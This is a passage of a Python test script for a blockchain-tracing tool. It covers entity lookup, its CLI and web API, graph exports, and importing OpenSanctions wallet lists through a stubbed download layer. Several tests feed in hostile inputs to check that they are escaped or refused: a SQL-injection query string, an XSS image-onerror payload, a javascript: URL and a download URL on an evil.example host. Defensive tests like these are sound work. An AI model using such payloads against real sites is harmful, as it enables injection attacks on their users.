    d119t = ents119.describe("fixb", chain="tron")
    check("an imported base58 key stored lower-case is marked case_lost; EVM keys are not",
          d119t["addresses"][0]["case_lost"] and not d119["addresses"][0]["case_lost"])
    bn119 = ents119.describe("binance", chain="btc", limit=1000)
    check("curated keys are listed as known.json spells them (base58 keeps its capitals)",
          any(a["publicKey"] == "1DEuKerATHWRfyB14s6QCt4LPkfCTx4zaW" and not a["case_lost"] for a in bn119["addresses"]),
          str(bn119["addresses"][:2]))
    check("--chain filters counts and listing", d119t["total"] == 1 and d119t["addresses"][0]["publicKey"] == TR119.lower()
          and not d119t["capped"], str(d119t["counts"]))
    full119 = ents119.describe("fixb", limit=1000)
    check("the hidden row's address is not listed", EV119[59] not in {a["publicKey"] for a in full119["addresses"]}
          and full119["shown"] == 65 and not full119["capped"], f"{full119['shown']} {EV119[59] in {a['publicKey'] for a in full119['addresses']}}")
    check("by name, alias and host", [ents119.describe(q, limit=1)["id"] for q in ("Fix B", "fixbee", "https://www.fixb.example/x")]
          == ["fixb"] * 3)
    run119 = lambda *a: CliRunner().invoke(cli119.app, list(a))
    o119 = run119("labels", "entity", "fixb")
    t119 = " ".join(o119.output.split())
    check("the command prints the record, counts per chain and source, and the capped message",
          o119.exit_code == 0 and "Fix B (fixb)" in t119 and "jurisdictions: MT" in t119
          and "addresses known on this machine: 65" in t119 and "by chain : eth 64, tron 1" in t119
          and "showing 50 of 65 addresses; --limit up to 1000" in t119, t119[-300:])
    o119b = run119("labels", "entity", "fixb", "--limit", "5000")
    check("--limit 5000 is refused naming the limit", o119b.exit_code == 2 and "--limit" in o119b.output and "1000" in o119b.output,
          o119b.output)
    o119c = run119("labels", "entity", "twin")
    check("several candidates are listed without addresses", o119c.exit_code == 0
          and "2 entities match twin" in o119c.output and "twin1" in o119c.output and "0x" not in o119c.output, o119c.output)
    o119d = run119("labels", "entity", "nobody-at-all")
    check("no match prints it and exits 1", o119d.exit_code == 1 and "no entity matches nobody-at-all" in o119d.output)
    off119 = chains119.OFFLINE
    o119e = run119("--offline", "labels", "entity", "fixb")
    chains119.OFFLINE = off119
    check("--offline gives the same output", o119e.exit_code == 0 and o119e.output == o119.output)
    j119 = json.loads(run119("labels", "entity", "fixb", "--json", "--limit", "3").output)
    check("--json prints the same object as the route", j119["shown"] == 3 and j119["total"] == 65 and j119["capped"],
          str(j119)[:200])
    wc119 = web119.create_app().test_client()
    g119 = wc119.get("/api/entity?q=fixb&limit=10")
    check("/api/entity returns the entity with at most limit addresses and capped",
          g119.status_code == 200 and g119.get_json()["schema"] == "Organization"
          and len(g119.get_json()["addresses"]) == 10 and g119.get_json()["capped"], str(g119.status_code))
    check("/api/entity: candidates 200, unknown 404, bad limit or chain 400, cross-site 403",
          wc119.get("/api/entity?q=twin").get_json().get("candidates") is not None
          and wc119.get("/api/entity?q=nobody").status_code == 404
          and wc119.get("/api/entity?q=fixb&limit=0").status_code == 400
          and wc119.get("/api/entity?q=fixb&limit=x").status_code == 400
          and wc119.get("/api/entity?q=fixb&chain=mars").status_code == 400
          and wc119.get("/api/entity?q=fixb", headers={"Sec-Fetch-Site": "cross-site"}).status_code == 403)
    check("a query with SQL in it is just text", wc119.get("/api/entity?q=x' OR '1'='1").status_code == 404)
finally:
    bulk119.DB_PATH, bulk119.HIDDEN_PATH = real119
    bulk119._reset()
    bulk119._hidden_cache.clear()
    labels._KNOWN.clear()

section("120. Contact lines name the entity; label text is the fallback (add-entity-model 2.3)")
import pathlib as pathlib120, copy as copy120
from chainrecon.labels import bulk as bulk120
from chainrecon import evidence as ev120, report as report120
dir120 = pathlib120.Path(tempfile.mkdtemp())
real120 = (bulk120.DB_PATH, bulk120.HIDDEN_PATH)
bulk120.DB_PATH, bulk120.HIDDEN_PATH = dir120 / "bulk_labels.sqlite", dir120 / "hidden_labels.json"
bulk120._reset()
H120, F120, M120, X120 = ("0x" + "91" * 20, "0x" + "92" * 20, "0x" + "93" * 20, "0x" + "94" * 20)
try:
    r120 = lambda key, name, actor: {"key": key, "chain": "eth", "name": name, "type": "exchange",
                                     "category": "exchange", "upstream": "", "licence": "CC0",
                                     "imported_at": "2026-11-21", "lastmod": "", "confidence": "high",
                                     "strength": 2, "kind": "attribution", "actor": actor}
    bulk120.replace_dataset({"dataset": "graphsense-tagpacks", "title": "gs", "source": "gs",
                             "source_kind": "research", "url": "", "licence": "MIT", "imported_at": "2026-11-21"},
                            [r120(H120, "Huobi 9 (hot wallet)", "huobi"), r120(F120, "Foo Exchange 3 (hot wallet)", ""),
                             r120(M120, "Mystery 4 (hot wallet)", "nope"), r120(X120, "mexc 2", "mxc")],
                            entities=[{"id": "mxc", "name": "MEXC Global"}])
    labels._KNOWN.clear()
    check("an old brand id gives the current name: huobi tag → HTX",
          labels.company(labels.label_of(H120), H120) == "HTX", labels.company(labels.label_of(H120), H120))
    check("without an entity the name comes from the label text, as before",
          labels.company(labels.label_of(F120), F120) == "Foo Exchange"
          and labels.company("Binance 14 (hot wallet)") == "Binance")
    check("an entity id with no record falls back to the label text",
          labels.company(labels.label_of(M120), M120) == "Mystery")
    check("MEXC's law-enforcement portal is found by entity id", ev120.LE_PORTALS_BY_ENTITY.get(
          labels.lookup(X120)["entity"]["id"]) == ev120.LE_PORTALS["MEXC"])
    base120 = {"type": "exchange", "risk": 10, "value_reached": 1.0, "symbol": "ETH", "usd_reached": None,
               "tx_count": 1, "kind": "attribution"}
    data120 = copy120.deepcopy(data)
    data120["key_findings"] = [dict(base120, address=H120, label="Huobi 9 (hot wallet)", memo="777"),
                               dict(base120, address=F120, label="Foo Exchange 3 (hot wallet)")]
    html120 = report120.render_html(data120, json.dumps(data120), "0" * 64, "x.json")
    check("the HTML case file names HTX for the memo deposit and lists HTX and Foo Exchange",
          "Deposit to HTX with memo" in html120 and "The funds reach Foo Exchange, HTX." in html120,
          html120[html120.find("Deposit to"):html120.find("Deposit to") + 80])
finally:
    bulk120.DB_PATH, bulk120.HIDDEN_PATH = real120
    bulk120._reset()
    labels._KNOWN.clear()

section("121. The entity in label JSON, graph nodes, counterparty groups and the side panel (add-entity-model 2.4)")
import pathlib as pathlib121
from chainrecon.labels import bulk as bulk121
from chainrecon import webapp as web121, steptrace as st121, chains as chains121, prices as prices121, trace as trace121
dir121 = pathlib121.Path(tempfile.mkdtemp())
real121 = (bulk121.DB_PATH, bulk121.HIDDEN_PATH, chains121.balance, chains121.transfers, prices121.native_price,
           chains121.exchange_deposits)
bulk121.DB_PATH, bulk121.HIDDEN_PATH = dir121 / "bulk_labels.sqlite", dir121 / "hidden_labels.json"
bulk121._reset()
K121, ME121, EV121 = "0x" + "a7" * 20, "0x" + "a8" * 20, "0x" + "a9" * 20
try:
    bulk121.replace_dataset({"dataset": "graphsense-tagpacks", "title": "gs", "source": "gs", "source_kind": "research",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-21"},
                            [{"key": K121, "chain": "eth", "name": "Fix K 1", "type": "exchange", "category": "exchange",
                              "upstream": "", "licence": "MIT", "imported_at": "2026-11-21", "lastmod": "",
                              "confidence": "high", "strength": 2, "kind": "attribution", "actor": "fixk"},
                             {"key": EV121, "chain": "eth", "name": "Evil 1", "type": "exchange", "category": "exchange",
                              "upstream": "", "licence": "MIT", "imported_at": "2026-11-21", "lastmod": "",
                              "confidence": "high", "strength": 2, "kind": "attribution", "actor": "evil"}],
                            entities=[{"id": "fixk", "name": "Fix K"}, {"id": "evil", "name": "<img src=x onerror=alert(1)>"}])
    labels._KNOWN.clear()
    wc121 = web121.create_app().test_client()
    j121 = wc121.get(f"/api/label?address={K121}").get_json()
    check("/api/label carries entity {id, name, how}",
          j121["entity"] == {"id": "fixk", "name": "Fix K", "how": "actor tag"}, str(j121))
    check("an unlabelled address has entity null", wc121.get(f"/api/label?address={ME121}").get_json()["entity"] is None)
    rows121 = [{"hash": "0xh1", "from": ME121, "to": K121, "value": 2.0, "symbol": "ETH", "timestamp": 1700000000},
               {"hash": "0xh2", "from": K121, "to": ME121, "value": 1.0, "symbol": "ETH", "timestamp": 1700000100}]
    chains121.balance = lambda a, c: 1.5
    chains121.transfers = lambda a, c, **k: list(rows121)
    prices121.native_price = lambda c="eth": None
    chains121.exchange_deposits = lambda *a, **k: []
    p121 = wc121.get(f"/api/profile?address={K121}&chain=eth").get_json()
    check("/api/profile carries the entity", p121.get("entity", {}).get("id") == "fixk", str(p121)[:300])
    g121 = st121.listing(rows121, ME121, "eth", view="counterparty")
    check("counterparty groups carry cp_entity {id, name}",
          g121["groups"] and all(g["cp_entity"] == {"id": "fixk", "name": "Fix K"} for g in g121["groups"]),
          str(g121.get("groups"))[:300])
    check("rows carry cp_entity too", all(r["cp_entity"]["id"] == "fixk" for r in st121.annotate(rows121, ME121, "eth")))
    nodes121 = {}
    real_flows121 = chains121.flows
    chains121.flows = lambda a, c, b, d="out", asset=None, rest=False: (
        ([(K121, 2.0, 1)] if a == ME121 else [], {"count": 0, "value": 0, "tx": 0}) if rest
        else ([(K121, 2.0, 1)] if a == ME121 else []))
    try:
        gr121 = trace121.build_graph(ME121, "eth", 1, 3)
        nodes121 = {n["id"]: n for n in gr121["nodes"]}
    finally:
        chains121.flows = real_flows121
    check("auto-trace graph nodes carry entity", nodes121.get(K121, {}).get("entity") == {"id": "fixk", "name": "Fix K"}
          and nodes121.get(ME121, {}).get("entity") is None, str(nodes121)[:300])
    from chainrecon import export as export121
    gml121 = export121.to_graphml(gr121, "eth") + export121.to_gexf(gr121, "eth")
    # add-graph-groups decision 5: exports carry each node's entity
    check("GraphML and GEXF exports carry the entity attribute", '<data key="n_entity_id">fixk</data>' in gml121
          and 'for="entity_id" value="fixk"' in gml121 and "Fix K 1" in gml121)
    html121 = (Path(__file__).parent / "src/chainrecon/web/index.html").read_text(encoding="utf-8")
    check("the side panel shows the entity name as escaped text with its id as a tooltip",
          "(p.entity?kv('entity',`<span title=\"${esc(p.entity.id)} · ${esc(p.entity.how)}\">${esc(p.entity.name)}</span>`):'')" in html121)
    check("a hostile entity name reaches the page only as JSON text",
          wc121.get(f"/api/label?address={EV121}").get_json()["entity"]["name"] == "<img src=x onerror=alert(1)>")
finally:
    (bulk121.DB_PATH, bulk121.HIDDEN_PATH, chains121.balance, chains121.transfers, prices121.native_price,
     chains121.exchange_deposits) = real121
    bulk121._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- OpenSanctions
section("122. Source versions, entity schema/topics/sanctions and holders upgraded in place (add-opensanctions 1.1)")
import sqlite3 as sqlite122, pathlib as pathlib122
from chainrecon.labels import bulk as bulk122, entities as entities122
dir122 = pathlib122.Path(tempfile.mkdtemp())
real122 = (bulk122.DB_PATH, bulk122.HIDDEN_PATH)
bulk122.DB_PATH, bulk122.HIDDEN_PATH = dir122 / "bulk_labels.sqlite", dir122 / "hidden_labels.json"
bulk122._reset()
E122 = "0x" + "22" * 20
try:
    old122 = sqlite122.connect(bulk122.DB_PATH)      # a database from add-entity-model
    old122.execute("CREATE TABLE datasets (dataset TEXT PRIMARY KEY, title TEXT, source TEXT, source_kind TEXT, "
                   "url TEXT, licence TEXT, count INTEGER, imported_at TEXT)")
    old122.execute("CREATE TABLE entities (id TEXT PRIMARY KEY, name TEXT, categories TEXT, jurisdictions TEXT, "
                   "website TEXT, aliases TEXT, source TEXT, dataset TEXT, lastmod TEXT, imported_at TEXT) WITHOUT ROWID")
    old122.execute("INSERT INTO datasets VALUES ('fixture122', 'fixture', 'fixture', 'research', '', 'CC0', 1, "
                   "'2026-11-20')")
    old122.execute("INSERT INTO entities VALUES ('kraken122', 'Kraken122', '[\"exchange\"]', '[\"us\"]', "
                   "'https://kraken.com', '[]', 'GraphSense', 'graphsense-tagpacks', '2026-10-14', '2026-11-20')")
    old122.commit()
    old122.close()
    c122 = bulk122._db()
    ecols122 = tuple(r[1] for r in c122.execute("PRAGMA table_info(entities)"))
    dcols122 = tuple(r[1] for r in c122.execute("PRAGMA table_info(datasets)"))
    hcols122 = tuple(r[1] for r in c122.execute("PRAGMA table_info(sanction_holders)"))
    check("an older database gains entities.schema/topics/sanctions, datasets.version and sanction_holders",
          ecols122 == bulk122.ENTITY_COLS and dcols122 == bulk122.DATASET_COLS
          and hcols122 == bulk122.HOLDER_COLS, f"{ecols122} {dcols122} {hcols122}")
    s122 = bulk122.stored_entity("kraken122")
    check("an entity stored before the upgrade reads as an Organization with no topics or sanctions",
          s122 and s122["schema"] == "Organization" and s122["topics"] == [] and s122["sanctions"] == [],
          str(s122))
    check("a dataset stored before the upgrade has an empty version",
          bulk122.datasets()["fixture122"]["version"] is None)
    bulk122.replace_dataset({"dataset": "graphsense-tagpacks", "title": "GraphSense", "source": "GraphSense",
                             "source_kind": "research", "url": "", "licence": "MIT",
                             "imported_at": "2026-11-21", "version": "v122"},
                            [{"key": E122, "chain": "eth", "name": "Kraken 1", "type": "exchange",
                              "category": "exchange", "upstream": "", "licence": "MIT",
                              "imported_at": "2026-11-21", "lastmod": "", "confidence": "service_data",
                              "strength": 2, "kind": "attribution", "actor": "kraken122"}],
                            entities=[{"id": "kraken122", "name": "Kraken122", "categories": ["exchange"],
                                       "jurisdictions": ["us"], "website": "https://kraken.com",
                                       "source": "GraphSense", "lastmod": "2026-10-14"}])
    check("a dataset stored after the upgrade keeps its version",
          bulk122.datasets()["graphsense-tagpacks"]["version"] == "v122")
    j122 = entities122.describe("kraken122")
    check("labels entity --json keeps its shape and adds schema Organization, topics [] and sanctions []",
          j122 and j122["schema"] == "Organization" and j122["sanctions"] == [] and j122["topics"] == []
          and j122["total"] == 1 and j122["addresses"][0]["publicKey"] == E122, str(j122))
    check("stored sanctions are read back as strings with the five keys only",
          bulk122._sanction_list('[{"authority": "OFAC", "program": 7, "extra": "x"}, "junk"]')
          == [{"authority": "OFAC", "program": "7", "list": "", "startDate": "", "sourceUrl": ""}]
          and bulk122._sanction_list("not json") == [])
    check("curated entities are Organizations with no sanctions",
          all(e["schema"] == "Organization" and e["sanctions"] == [] for e in labels.curated_entities().values()))
finally:
    bulk122.DB_PATH, bulk122.HIDDEN_PATH = real122
    bulk122._reset()

section("123. OpenSanctions sources: version check, streamed download, two-pass parse, skips (add-opensanctions 1.2)")
import json as json123, pathlib as pathlib123, requests as requests123
from chainrecon.labels import bulk as bulk123, opensanctions as os123
from chainrecon import config as config123
dir123 = pathlib123.Path(tempfile.mkdtemp())
real123 = (bulk123.DB_PATH, bulk123.HIDDEN_PATH, os123.requests.get)
bulk123.DB_PATH, bulk123.HIDDEN_PATH = dir123 / "bulk_labels.sqlite", dir123 / "hidden_labels.json"
bulk123._reset()
BTC123, TRON123, ETH123 = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", "0x" + "23" * 20


def ftm123(*ents):
    return "\n".join(json123.dumps(e) for e in ents) + "\n"


def wallet123(i, key=None, cur=None, holder="NK-h1", **props):
    p = {"holder": [holder]} if holder else {}
    if key:
        p["publicKey"] = [key]
    if cur:
        p["currency"] = [cur]
    p.update(props)
    return {"id": f"w{i}", "schema": "CryptoWallet", "properties": p}


HOLDER123 = {"id": "NK-h1", "schema": "Organization", "caption": "Garantex",
             "properties": {"name": ["Garantex"], "alias": ["Garantex Europe OU"], "country": ["ru"],
                            "topics": ["sanction"], "birthDate": ["1970-01-01"]}}
SANCTION123 = {"id": "s1", "schema": "Sanction",
               "properties": {"entity": ["NK-h1"], "authority": ["Office of Foreign Assets Control"],
                              "program": ["CYBER2"], "startDate": ["2022-04-05"],
                              "sourceUrl": ["https://ofac.treasury.gov/x"]}}
GOOD123 = ftm123(wallet123(1, BTC123, "XBT"), wallet123(2, TRON123, "USDT"), wallet123(3, ETH123, "ETH"),
                 wallet123(4, "48abc", "XMR"), wallet123(5, None, None, accountId=["12345"]),
                 wallet123(6, "not-an-address", "ETH"), HOLDER123, SANCTION123,
                 {"id": "NK-other", "schema": "Person", "properties": {"name": ["Somebody else"]}})
FILES123 = {}           # source → (version, ftm text, artifact url override)
SEEN123 = []


class Resp123:
    def __init__(self, url, body=b"", data=None, status=200):
        self.url, self.status_code, self._body, self._data = url, status, body, data
        self.headers = {"Content-Length": str(len(body))} if body else {}

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests123.HTTPError(f"{self.status_code} for {self.url}")

    def json(self):
        return self._data

    def iter_content(self, chunk_size=1):
        for i in range(0, len(self._body), 7):
            yield self._body[i:i + 7]

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


def get123(url, timeout=None, stream=False, **kw):
    SEEN123.append(url)
    if url == os123.CATALOG_URL:
        return Resp123(url, data={"datasets": [
            {"name": "us_ofac_sdn", "type": "source", "tags": ["sector.crypto"]},
            {"name": "ransomwhere", "type": "source", "tags": ["sector.crypto"]},
            {"name": "xx_new_crypto", "type": "source", "tags": ["sector.crypto"]},
            {"name": "eu_fsf", "type": "source", "tags": ["list.sanction"]}]})
    for src, (ver, text, art) in FILES123.items():
        if url == f"{os123.BASE}/datasets/latest/{src}/index.json":
            if text is None:
                raise requests123.ConnectionError("no route to host")
            return Resp123(f"{os123.BASE}/artifacts/{src}/{ver}/index.json", data={
                "version": ver, "title": f"Title {src}", "publisher": {"name": f"Publisher {src}"},
                "resources": [{"name": "entities.ftm.json",
                               "url": art or f"{os123.BASE}/artifacts/{src}/{ver}/entities.ftm.json"}]})
        if url.endswith(f"/artifacts/{src}/{ver}/entities.ftm.json"):
            return Resp123(url, body=text.encode())
    raise requests123.ConnectionError(f"unexpected url {url}")


os123.requests.get = get123
try:
    FILES123["us_ofac_sdn"] = ("v1", GOOD123, None)
    title123, n123, err123, note123 = os123.import_source("us_ofac_sdn", today="2026-11-20")
    rows123 = {r["key"]: r for k in (BTC123, TRON123, ETH123) for r in bulk123.imported_rows(k)}
    check("first import stores the usable wallets as dataset os-us_ofac_sdn",
          err123 is None and n123 == 3 and title123 == "OpenSanctions us_ofac_sdn"
          and {r["dataset"] for r in rows123.values()} == {"os-us_ofac_sdn"}, f"{n123} {err123}")
    check("USDT with a T… address is stored on tron, XBT on btc",
          rows123[TRON123.lower()]["chain"] == "tron" and rows123[BTC123.lower()]["chain"] == "btc")
    check("account ids, Monero and invalid addresses are skipped and counted",
          "1 exchange account ids without an address" in note123
          and "1 on chains ChainRecon does not trace (XMR 1)" in note123
          and "1 that are not valid addresses" in note123 and "version v1" in note123, note123)
    ds123 = bulk123.datasets()["os-us_ofac_sdn"]
    check("the dataset records version, licence and source kind",
          ds123["version"] == "v1" and ds123["licence"] == "CC BY-NC 4.0"
          and ds123["source_kind"] == "official-list" and ds123["count"] == 3, str(ds123))
    check("the temporary download is removed", not list(config123.DATA_DIR.glob("opensanctions-*.tmp")))
    SEEN123.clear()
    _, n123b, err123b, note123b = os123.import_source("us_ofac_sdn", today="2026-11-21")
    check("an unchanged version is not downloaded again and its rows stay",
          n123b is None and err123b is None and note123b.startswith("unchanged since v1")
          and not any(u.endswith("entities.ftm.json") for u in SEEN123)
          and len(bulk123.imported_rows(BTC123)) == 1, f"{note123b} {SEEN123}")
    FILES123["us_ofac_sdn"] = ("v2", GOOD123[:-40], None)          # cut inside the last line
    _, n123c, err123c, _ = os123.import_source("us_ofac_sdn", today="2026-11-21")
    check("a truncated file keeps the previous copy",
          n123c == 0 and "could not read the file" in err123c
          and "kept the previous copy (3 addresses" in err123c
          and bulk123.datasets()["os-us_ofac_sdn"]["version"] == "v1", str(err123c))
    FILES123["us_ofac_sdn"] = ("v3", GOOD123, None)
    _, n123d, err123d, _ = os123.import_source("us_ofac_sdn", today="2026-11-21", limit=100)
    check("a file over the cap keeps the previous copy",
          n123d == 0 and "cap" in err123d and "kept the previous copy" in err123d, str(err123d))
    FILES123["us_ofac_sdn"] = ("v4", GOOD123, "https://evil.example/entities.ftm.json")
    _, n123e, err123e, _ = os123.import_source("us_ofac_sdn", today="2026-11-21")
    check("an artifact URL outside data.opensanctions.org is refused",
          n123e == 0 and "outside data.opensanctions.org" in err123e
          and not any("evil.example" in u for u in SEEN123), str(err123e))
    FILES123.clear()
    expired123 = ftm123(wallet123(1, BTC123, "BTC", holder=None),
                        wallet123(2, ETH123, "ETH", holder=None),
                        {"id": "o1", "schema": "Sanction", "properties": {
                            "entity": ["w1"], "authority": ["NBCTF"], "authorityId": ["FO 1/23"],
                            "provisions": ["FO (Forfeiture)"], "endDate": ["2026-07-31"]}},
                        {"id": "o2", "schema": "Sanction", "properties": {
                            "entity": ["w2"], "authority": ["NBCTF"], "authorityId": ["FO 2/26"],
                            "provisions": ["FO (Forfeiture)"], "endDate": ["2027-01-01"],
                            "sourceUrl": ["javascript:alert(1)", "https://matal.example/fo-226/"]}})
    FILES123["il_mod_crypto"] = ("v1", expired123, None)
    FILES123["gb_fcdo_sanctions"] = ("v1", None, None)               # unreachable
    FILES123["us_fbi_lazarus_crypto"] = ("v1", GOOD123, None)
    res123 = {r[0]: r for r in os123.update(timeout=5)}
    check("one unreachable source does not stop the others",
          res123["OpenSanctions gb_fcdo_sanctions"][1] == 0
          and "no route to host" in res123["OpenSanctions gb_fcdo_sanctions"][2]
          and "no previous copy to keep" in res123["OpenSanctions gb_fcdo_sanctions"][2]
          and res123["OpenSanctions us_fbi_lazarus_crypto"][1] == 3, str(res123))
    il123 = bulk123.imported_rows(ETH123)
    il123 = [r for r in il123 if r["dataset"] == "os-il_mod_crypto"]
    check("an order that ended before today is skipped; a current one is kept with its order number",
          res123["OpenSanctions il_mod_crypto"][1] == 1
          and "1 whose orders ended before today" in res123["OpenSanctions il_mod_crypto"][3]
          and il123 and json123.loads(il123[0]["sanction"])["program"] == "FO 2/26: FO (Forfeiture)",
          str(res123["OpenSanctions il_mod_crypto"]))
    check("only an http(s) source URL is kept",
          json123.loads(il123[0]["sanction"])["sourceUrl"] == "https://matal.example/fo-226/")
    check("a new sector.crypto source in the catalog is named as not imported; ransomwhere is not",
          "xx_new_crypto" in res123["OpenSanctions catalog"][3]
          and "ransomwhere" not in res123["OpenSanctions catalog"][3])
    check("every request went to data.opensanctions.org over https",
          all(u.startswith("https://data.opensanctions.org/") for u in SEEN123), str(SEEN123))
finally:
    bulk123.DB_PATH, bulk123.HIDDEN_PATH, os123.requests.get = real123
    bulk123._reset()

section("124. OpenSanctions rows: types, holders, lookup order among official lists (add-opensanctions 1.3)")
import json as json124, pathlib as pathlib124
from chainrecon.labels import bulk as bulk124, opensanctions as os124
dir124 = pathlib124.Path(tempfile.mkdtemp())
real124 = (bulk124.DB_PATH, bulk124.HIDDEN_PATH)
bulk124.DB_PATH, bulk124.HIDDEN_PATH = dir124 / "bulk_labels.sqlite", dir124 / "hidden_labels.json"
bulk124._reset()
labels._KNOWN.clear()
FBI124, BOTH124, GONE124, TAG124 = ("0x" + "a1" * 20, "0x" + "a2" * 20, "0x" + "a3" * 20, "0x" + "a4" * 20)


def parsed124(*wallets, holders=None):
    return {"wallets": [{"id": f"w{i}", "key": k, "chain": "eth", "holders": [h] if h else [],
                         "topics": [], "source_url": "", "sanctions": []}
                        for i, (k, h) in enumerate(wallets)],
            "holders": holders or {}, "skipped": {}}


LAZ124 = {"NK-laz": {"id": "NK-laz", "schema": "Organization", "name": "Lazarus Group", "aliases": ["APT38"],
                     "jurisdictions": ["kp"], "website": "", "topics": ["crime.cyber"], "lastmod": "2024-07-26",
                     "sanctions": [{"authority": "Office of Foreign Assets Control", "program": "DPRK3",
                                    "startDate": "2019-09-13", "sourceUrl": "https://ofac.treasury.gov/x"}]}}


def store124(source, parsed, publisher):
    rows, holders = os124.rows_for(source, parsed, publisher, "2026-11-21", "v1")
    return bulk124.replace_dataset({"dataset": os124.dataset_name(source), "title": source, "source": source,
                                    "source_kind": "official-list", "url": "", "licence": os124.LICENCE,
                                    "imported_at": "2026-11-21", "version": "v1"}, rows, holders=holders)


try:
    store124("us_fbi_lazarus_crypto", parsed124((FBI124, "NK-laz"), (BOTH124, "NK-laz"), holders=LAZ124),
             "Federal Bureau of Investigation")
    store124("us_ofac_sdn", parsed124((BOTH124, "NK-laz"), (GONE124, "NK-laz"), holders=LAZ124),
             "Office of Foreign Assets Control")
    f124 = labels.lookup(FBI124)
    check("an address only on the FBI list is scam/hack, risk 100 from dprk (add-risk-engine), named after its holder, not sanctioned",
          f124["type"] == "scam" and f124["category"] == "hack" and labels.risk_score(FBI124) == 100
          and f124["name"] == "Lazarus Group — Federal Bureau of Investigation attribution"
          and not f124.get("sanctioned_as"), str(f124))
    check("its entity is the holder, resolved from the sanctions list",
          f124["entity"] == {"id": "os:NK-laz", "name": "Lazarus Group", "how": "sanctions list"},
          str(f124["entity"]))
    b124 = labels.lookup(BOTH124)
    check("an address on the FBI and OFAC lists is sanctioned (the sanctions row wins)",
          b124["type"] == "sanctioned" and b124["dataset"] == "os-us_ofac_sdn"
          and b124["name"] == "OFAC SDN (sanctioned): Lazarus Group"
          and b124["sanctioned_as"] == "Lazarus Group" and "entity name from" not in b124["source"], str(b124))
    claim124 = json124.loads(bulk124.imported_rows(BOTH124)[0]["sanction"]
                             if bulk124.imported_rows(BOTH124)[0]["dataset"] == "os-us_ofac_sdn"
                             else bulk124.imported_rows(BOTH124)[1]["sanction"])
    check("the OFAC row carries list, authority, programme, start date and URL from the holder's sanctions",
          claim124 == {"list": "OFAC SDN", "authority": "Office of Foreign Assets Control", "program": "DPRK3",
                       "startDate": "2019-09-13", "sourceUrl": "https://ofac.treasury.gov/x"}, str(claim124))
    store124("us_ofac_sdn", parsed124((BOTH124, "NK-laz"), holders=LAZ124), "Office of Foreign Assets Control")
    check("a wallet taken off the list loses its row on the next import",
          labels.lookup(GONE124) is None and bulk124.imported_rows(GONE124) == [])
    bulk124.replace_dataset({"dataset": "ofac-0xb10c", "title": "OFAC", "source": "0xB10C",
                             "source_kind": "official-list", "url": "", "licence": "MIT",
                             "imported_at": "2026-11-21"},
                            [{"key": BOTH124, "chain": "eth", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "OFAC", "licence": "MIT",
                              "imported_at": "2026-11-21", "lastmod": "", "confidence": "authority_data",
                              "strength": 3, "kind": "attribution", "actor": ""}])
    check("with 0xB10C's copy too, the row naming the holder is shown",
          labels.lookup(BOTH124)["dataset"] == "os-us_ofac_sdn")
    bulk124.replace_dataset({"dataset": "graphsense-tagpacks", "title": "GraphSense", "source": "GraphSense",
                             "source_kind": "research", "url": "", "licence": "MIT", "imported_at": "2026-11-21"},
                            [{"key": TAG124, "chain": "eth", "name": "Some mixer", "type": "unknown",
                              "category": "sanction", "upstream": "", "licence": "MIT", "imported_at": "2026-11-21",
                              "lastmod": "", "confidence": "authority_data", "strength": 3, "kind": "attribution",
                              "actor": "", "sanction": json124.dumps({"name": "Some mixer", "list": "OFAC"})}])
    check("a sanctions tag from another dataset still does not make an address sanctioned",
          labels.lookup(TAG124)["type"] == "unknown" and bulk124.sanctions_notes(TAG124))
finally:
    bulk124.DB_PATH, bulk124.HIDDEN_PATH = real124
    bulk124._reset()
    labels._KNOWN.clear()

section("125. Sanctions-list holders as os: entities: kept properties only, merged across lists (add-opensanctions 1.4)")
import json as json125, pathlib as pathlib125, sqlite3
from chainrecon.labels import bulk as bulk125, opensanctions as os125, entities as entities125
dir125 = pathlib125.Path(tempfile.mkdtemp())
real125 = (bulk125.DB_PATH, bulk125.HIDDEN_PATH)
bulk125.DB_PATH, bulk125.HIDDEN_PATH = dir125 / "bulk_labels.sqlite", dir125 / "hidden_labels.json"
bulk125._reset()
labels._KNOWN.clear()
P125, G125 = "0x" + "b1" * 20, ["0x" + "b2" * 20, "0x" + "b3" * 20, "0x" + "b4" * 20]
person125 = {"id": "NK-p", "schema": "Person", "caption": "Ivan Example",
             "properties": {"name": ["Ivan Example"], "alias": ["I. Example"], "nationality": ["ru"],
                            "birthDate": ["1980-02-03"], "passportNumber": ["P1234567"],
                            "idNumber": ["ID-99"], "taxNumber": ["TAX-1"], "address": ["Lenina 1, Moscow"],
                            "topics": ["sanction"]}}
file125 = dir125 / "person.ftm.json"
file125.write_text("\n".join(json125.dumps(e) for e in (
    {"id": "w1", "schema": "CryptoWallet", "properties": {"publicKey": [P125], "currency": ["ETH"],
                                                           "holder": ["NK-p"]}},
    person125,
    {"id": "s1", "schema": "Sanction", "properties": {"entity": ["NK-p"], "authority": ["FCDO"],
                                                       "program": ["Russia"], "startDate": ["2024-05-01"]}})) + "\n")


def store125(source, parsed, publisher="Pub"):
    rows, holders = os125.rows_for(source, parsed, publisher, "2026-11-21", "v1")
    return bulk125.replace_dataset({"dataset": os125.dataset_name(source), "title": source, "source": source,
                                    "source_kind": "official-list", "url": "", "licence": os125.LICENCE,
                                    "imported_at": "2026-11-21", "version": "v1"}, rows, holders=holders)


def garantex125(source, key, program):
    return {"wallets": [{"id": "w", "key": key, "chain": "eth", "holders": ["NK-g"], "topics": [],
                         "source_url": "", "sanctions": []}],
            "holders": {"NK-g": {"id": "NK-g", "schema": "Organization" if source != "gb_fcdo_sanctions"
                                 else "Company", "name": "Garantex" if source != "gb_fcdo_sanctions"
                                 else "GARANTEX EUROPE OU", "aliases": [], "jurisdictions": ["ee"],
                                 "website": "https://garantex.org/" if source == "us_ofac_sdn" else "",
                                 "topics": ["sanction"], "lastmod": "2026-11-01",
                                 "sanctions": [{"authority": source, "program": program, "startDate": "",
                                                "sourceUrl": ""}]}}, "skipped": {}}


try:
    store125("jp_mof_sanctions", os125.parse(file125, "2026-11-21"))
    raw125 = sqlite3.connect(bulk125.DB_PATH)
    dump125 = " ".join(str(v) for tbl in ("entities", "sanction_holders", "imported")
                       for row in raw125.execute(f"SELECT * FROM {tbl}").fetchall() for v in row)
    raw125.close()
